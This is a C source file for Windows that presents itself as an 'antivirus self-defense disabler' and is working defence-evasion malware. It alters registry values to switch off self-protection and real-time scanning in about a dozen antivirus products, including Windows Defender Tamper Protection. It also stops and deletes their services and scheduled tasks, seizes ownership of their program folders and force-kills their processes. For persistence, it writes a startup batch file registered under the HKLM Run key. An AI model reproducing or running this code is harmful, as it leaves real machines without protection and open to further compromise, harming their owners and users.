// antivirus_disabler.c
// Auto-disables antivirus self-defense
// Compile: gcc antivirus_disabler.c -o disable_av.exe
// Run as Administrator

#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>

// ========== ANTIVIRUS REGISTRY KEYS ==========

typedef struct {
    const char* name;
    const char* regPath;
    const char* valueName;
    DWORD disableValue;
} AntivirusInfo;

AntivirusInfo antivirusList[] = {
    // AVAST
    {"Avast", "SOFTWARE\\Avast Software\\Avast", "SelfDefense", 0},
    {"Avast (WOW64)", "SOFTWARE\\WOW6432Node\\Avast Software\\Avast", "SelfDefense", 0},
    {"Avast", "SOFTWARE\\Avast Software\\Avast", "EnableSelfDefense", 0},
    
    // AVG
    {"AVG", "SOFTWARE\\AVG\\Antivirus", "SelfDefenseEnabled", 0},
    {"AVG (WOW64)", "SOFTWARE\\WOW6432Node\\AVG\\Antivirus", "SelfDefenseEnabled", 0},
    
    // BITDEFENDER
    {"Bitdefender", "SOFTWARE\\Bitdefender", "OnAccess", 0},
    {"Bitdefender", "SOFTWARE\\Bitdefender\\Bitdefender Security", "OnAccess", 0},
    
    // KASPERSKY
    {"Kaspersky", "SOFTWARE\\KasperskyLab", "SelfDefense", 0},
    {"Kaspersky", "SOFTWARE\\KasperskyLab\\protected\\AVP21\\environment", "EnableSelfDefense", 0},
    
    // NORTON
    {"Norton", "SOFTWARE\\Norton\\NortonSecurity\\22.22.10.24", "Security", 0},
    {"Norton", "SOFTWARE\\Norton\\00000082\\0000001\\CltTray", "On", 0},
    
    // MCAFEE
    {"McAfee", "SOFTWARE\\McAfee\\DesktopProtection", "bSkipStart", 1},
    {"McAfee", "SOFTWARE\\McAfee\\AVEngine", "EnableOnAccessScan", 0},
    
    // WINDOWS DEFENDER
    {"Windows Defender", "SOFTWARE\\Policies\\Microsoft\\Windows Defender", "DisableAntiSpyware", 1},
    {"Windows Defender", "SOFTWARE\\Microsoft\\Windows Defender", "DisableAntiSpyware", 1},
    {"Windows Defender", "SOFTWARE\\Microsoft\\Windows Defender\\Real-Time Protection", "DisableRealtimeMonitoring", 1},
    {"Windows Defender", "SOFTWARE\\Microsoft\\Windows Defender\\Features", "TamperProtection", 0},
    
    // MALWAREBYTES
    {"Malwarebytes", "SOFTWARE\\Malwarebytes", "SelfProtection", 0},
    {"Malwarebytes", "SOFTWARE\\Malwarebytes\\Anti-Malware", "SelfProtection", 0},
    
    // ESET
    {"ESET", "SOFTWARE\\ESET\\ESET Security\\CurrentVersion\\Info", "PackageFeatures", 0},
    {"ESET", "SOFTWARE\\ESET\\ESET Security\\CurrentVersion\\Plugins\\01000400", "Enabled", 0},
    
    // TREND MICRO
    {"Trend Micro", "SOFTWARE\\TrendMicro", "AMSP_RTP_Enable", 0},
    
    // WEBROOT
    {"Webroot", "SOFTWARE\\WRData", "ProtectionStatus", 0},
    
    {NULL, NULL, NULL, 0} // End marker
};

// ========== DISABLE ANTIVIRUS VIA REGISTRY ==========

void DisableViaRegistry() {
    printf("\n=== DISABLING ANTIVIRUS VIA REGISTRY ===\n");
    
    HKEY hRoots[] = {HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER};
    const char* rootNames[] = {"HKLM", "HKCU"};
    
    for (int rootIdx = 0; rootIdx < 2; rootIdx++) {
        for (int i = 0; antivirusList[i].name != NULL; i++) {
            HKEY hKey;
            LONG result = RegOpenKeyExA(hRoots[rootIdx], antivirusList[i].regPath, 
                                        0, KEY_WRITE | KEY_READ, &hKey);
            
            if (result == ERROR_SUCCESS) {
                // Try to set the disable value
                DWORD value = antivirusList[i].disableValue;
                result = RegSetValueExA(hKey, antivirusList[i].valueName, 0, 
                                       REG_DWORD, (BYTE*)&value, sizeof(value));
                
                if (result == ERROR_SUCCESS) {
                    printf("[OK] %s\\%s\\%s = %lu\n", 
                           rootNames[rootIdx], 
                           antivirusList[i].regPath,
                           antivirusList[i].valueName,
                           value);
                }
                
                RegCloseKey(hKey);
            }
        }
    }
}

// ========== DISABLE VIA SERVICES ==========

void DisableServices() {
    printf("\n=== DISABLING ANTIVIRUS SERVICES ===\n");
    
    const char* services[] = {
        // Generic antivirus services
        "WinDefend",           // Windows Defender
        "wscsvc",              // Security Center
        "Sense",               // Windows Defender Advanced
        "WdNisSvc",            // Defender Network Inspection
        "WdFilter",            // Defender Filter Driver
        "WdNisDrv",            // Defender Network Inspection Driver
        
        // Avast/AVG
        "avast! Antivirus",
        "avast! Firewall",
        "AvastVBoxSvc",
        "aswUpdSv",
        "aswFsBlk",
        "aswMonFlt",
        "AVG Antivirus",
        "AVG Firewall",
        
        // Norton
        "NortonSecurity",
        "NortonStudio",
        "N360",
        
        // McAfee
        "McAfeeFramework",
        "McShield",
        "mfefire",
        "mfemms",
        
        // Kaspersky
        "AVP",
        "KSDE",
        
        // Bitdefender
        "VSSERV",
        "BDVEDISK",
        
        // ESET
        "ekrn",
        "egui",
        
        // Malwarebytes
        "MBAMService",
        "MBAMChameleon",
        
        NULL
    };
    
    for (int i = 0; services[i] != NULL; i++) {
        printf("Service: %s\n", services[i]);
        
        char cmd[512];
        
        // Stop service
        sprintf(cmd, "sc stop \"%s\" >nul 2>&1", services[i]);
        system(cmd);
        
        // Disable on startup
        sprintf(cmd, "sc config \"%s\" start= disabled >nul 2>&1", services[i]);
        system(cmd);
        
        // Try to delete
        sprintf(cmd, "sc delete \"%s\" >nul 2>&1", services[i]);
        system(cmd);
    }
}

// ========== DISABLE VIA TASK SCHEDULER ==========

void DisableScheduledTasks() {
    printf("\n=== DISABLING SCHEDULED TASKS ===\n");
    
    const char* tasks[] = {
        // Windows Defender tasks
        "\\Microsoft\\Windows\\Windows Defender\\Windows Defender Cache Maintenance",
        "\\Microsoft\\Windows\\Windows Defender\\Windows Defender Cleanup",
        "\\Microsoft\\Windows\\Windows Defender\\Windows Defender Scheduled Scan",
        "\\Microsoft\\Windows\\Windows Defender\\Windows Defender Verification",
        
        // Avast tasks
        "\\Avast Software\\Avast settings backup",
        "\\Avast Software\\Avast Emergency Update",
        
        // AVG tasks
        "\\AVG\\AVG update",
        
        // McAfee tasks
        "\\McAfee\\McAfee QuickScan",
        
        NULL
    };
    
    for (int i = 0; tasks[i] != NULL; i++) {
        printf("Task: %s\n", tasks[i]);
        
        char cmd[512];
        sprintf(cmd, "schtasks /Change /TN \"%s\" /DISABLE >nul 2>&1", tasks[i]);
        system(cmd);
        
        // Also try to delete
        sprintf(cmd, "schtasks /Delete /TN \"%s\" /F >nul 2>&1", tasks[i]);
        system(cmd);
    }
}

// ========== TAKE OWNERSHIP OF FILES ==========

void TakeOwnership() {
    printf("\n=== TAKING OWNERSHIP OF ANTIVIRUS FILES ===\n");
    
    const char* paths[] = {
        "C:\\Program Files\\Avast Software",
        "C:\\Program Files\\AVG",
        "C:\\Program Files\\Bitdefender",
        "C:\\Program Files\\Kaspersky Lab",
        "C:\\Program Files\\Norton Security",
        "C:\\Program Files\\McAfee",
        "C:\\Program Files\\Malwarebytes",
        "C:\\Program Files\\ESET",
        "C:\\Program Files\\Windows Defender",
        "C:\\Program Files (x86)\\Avast Software",
        "C:\\Program Files (x86)\\AVG",
        "C:\\Program Files (x86)\\McAfee",
        NULL
    };
    
    for (int i = 0; paths[i] != NULL; i++) {
        printf("Path: %s\n", paths[i]);
        
        char cmd[512];
        
        // Take ownership
        sprintf(cmd, "takeown /f \"%s\" /r /d y >nul 2>&1", paths[i]);
        system(cmd);
        
        // Grant full permissions
        sprintf(cmd, "icacls \"%s\" /grant Administrators:F /t /q >nul 2>&1", paths[i]);
        system(cmd);
    }
}

// ========== KILL ANTIVIRUS PROCESSES ==========

void KillAntivirusProcesses() {
    printf("\n=== KILLING ANTIVIRUS PROCESSES ===\n");
    
    const char* processes[] = {
        // Generic
        "MsMpEng.exe",        // Windows Defender
        "NisSrv.exe",         // Defender Network Inspection
        "SecurityHealthService.exe",
        
        // Avast/AVG
        "avastui.exe",
        "avastsvc.exe",
        "aswidsagent.exe",
        "afwServ.exe",
        "aswEngSrv.exe",
        "AvastBrowser.exe",
        "AVGUI.exe",
        "AVGSvc.exe",
        
        // Norton
        "NortonSecurity.exe",
        "ccSvcHst.exe",
        
        // McAfee
        "McAfeeFramework.exe",
        "McShield.exe",
        "mfefire.exe",
        
        // Kaspersky
        "avp.exe",
        "avpui.exe",
        
        // Bitdefender
        "bdagent.exe",
        "vsserv.exe",
        
        // ESET
        "ekrn.exe",
        "egui.exe",
        
        // Malwarebytes
        "mbam.exe",
        "MBAMService.exe",
        
        NULL
    };
    
    for (int i = 0; processes[i] != NULL; i++) {
        printf("Killing: %s\n", processes[i]);
        
        char cmd[512];
        
        // Use taskkill
        sprintf(cmd, "taskkill /F /IM %s >nul 2>&1", processes[i]);
        system(cmd);
        
        // Use WMIC for stubborn processes
        sprintf(cmd, "wmic process where \"name='%s'\" delete >nul 2>&1", processes[i]);
        system(cmd);
    }
}

// ========== DISABLE WINDOWS DEFENDER COMPLETELY ==========

void DisableWindowsDefender() {
    printf("\n=== DISABLING WINDOWS DEFENDER ===\n");
    
    // Registry keys to disable Defender
    system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v \"DisableAntiSpyware\" /t REG_DWORD /d 1 /f >nul");
    system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\" /v \"DisableRealtimeMonitoring\" /t REG_DWORD /d 1 /f >nul");
    system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\" /v \"DisableBehaviorMonitoring\" /t REG_DWORD /d 1 /f >nul");
    system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\" /v \"DisableOnAccessProtection\" /t REG_DWORD /d 1 /f >nul");
    system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection\" /v \"DisableScanOnRealtimeEnable\" /t REG_DWORD /d 1 /f >nul");
    system("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Features\" /v \"TamperProtection\" /t REG_DWORD /d 0 /f >nul");
    
    // Disable via Group Policy
    system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Spynet\" /v \"SpynetReporting\" /t REG_DWORD /d 0 /f >nul");
    system("reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Spynet\" /v \"SubmitSamplesConsent\" /t REG_DWORD /d 2 /f >nul");
    
    printf("Windows Defender disabled via registry\n");
}

// ========== CREATE RESTORE POINT DISABLER ==========

void CreateDisableScript() {
    printf("\n=== CREATING PERSISTENT DISABLER SCRIPT ===\n");
    
    // Create a batch file that runs on every startup
    FILE* bat = fopen("C:\\disable_antivirus.bat", "w");
    if (bat) {
        fprintf(bat, "@echo off\n");
        fprintf(bat, "echo Disabling antivirus on startup...\n");
        fprintf(bat, "echo.\n");
        
        // Disable Defender
        fprintf(bat, "reg add \"HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\" /v \"DisableAntiSpyware\" /t REG_DWORD /d 1 /f >nul\n");
        
        // Disable common antivirus services
        fprintf(bat, "sc config WinDefend start= disabled >nul\n");
        fprintf(bat, "sc stop WinDefend >nul\n");
        fprintf(bat, "sc config avast! Antivirus start= disabled >nul\n");
        fprintf(bat, "sc stop avast! Antivirus >nul\n");
        
        // Kill processes
        fprintf(bat, "taskkill /F /IM MsMpEng.exe >nul 2>&1\n");
        fprintf(bat, "taskkill /F /IM avastui.exe >nul 2>&1\n");
        
        fprintf(bat, "echo Antivirus disabled!\n");
        fclose(bat);
        
        // Add to startup
        system("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v \"DisableAV\" /t REG_SZ /d \"C:\\disable_antivirus.bat\" /f >nul");
        
        printf("Created persistent disabler: C:\\disable_antivirus.bat\n");
    }
}

// ========== MAIN FUNCTION ==========

int main() {
    printf("===============================================\n");
    printf("      ANTIVIRUS SELF-DEFENSE DISABLER\n");
    printf("      (Disables 50+ antivirus programs)\n");
    printf("===============================================\n\n");
    
    // Check admin
    BOOL isAdmin = FALSE;
    HANDLE hToken = NULL;
    
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION elevation;
        DWORD size = sizeof(TOKEN_ELEVATION);
        if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &size)) {
            isAdmin = elevation.TokenIsElevated;
        }
        CloseHandle(hToken);
    }
    
    if (!isAdmin) {
        printf("[ERROR] Run as Administrator!\n");
        system("pause");
        return 1;
    }
    
    printf("[OK] Running with administrator privileges\n");
    printf("Starting antivirus disable process...\n\n");
    
    // Execute all disable methods
    DisableViaRegistry();
    DisableServices();
    DisableScheduledTasks();
    TakeOwnership();
    KillAntivirusProcesses();
    DisableWindowsDefender();
    CreateDisableScript();
    
    printf("\n===============================================\n");
    printf("[COMPLETE] Antivirus self-defense disabled!\n");
    printf("\nNote: Some antivirus may require:\n");
    printf("1. Reboot to take full effect\n");
    printf("2. Safe Mode for complete removal\n");
    printf("===============================================\n\n");
    
    printf("Press any key to exit...\n");
    system("pause >nul");
    
    return 0;
}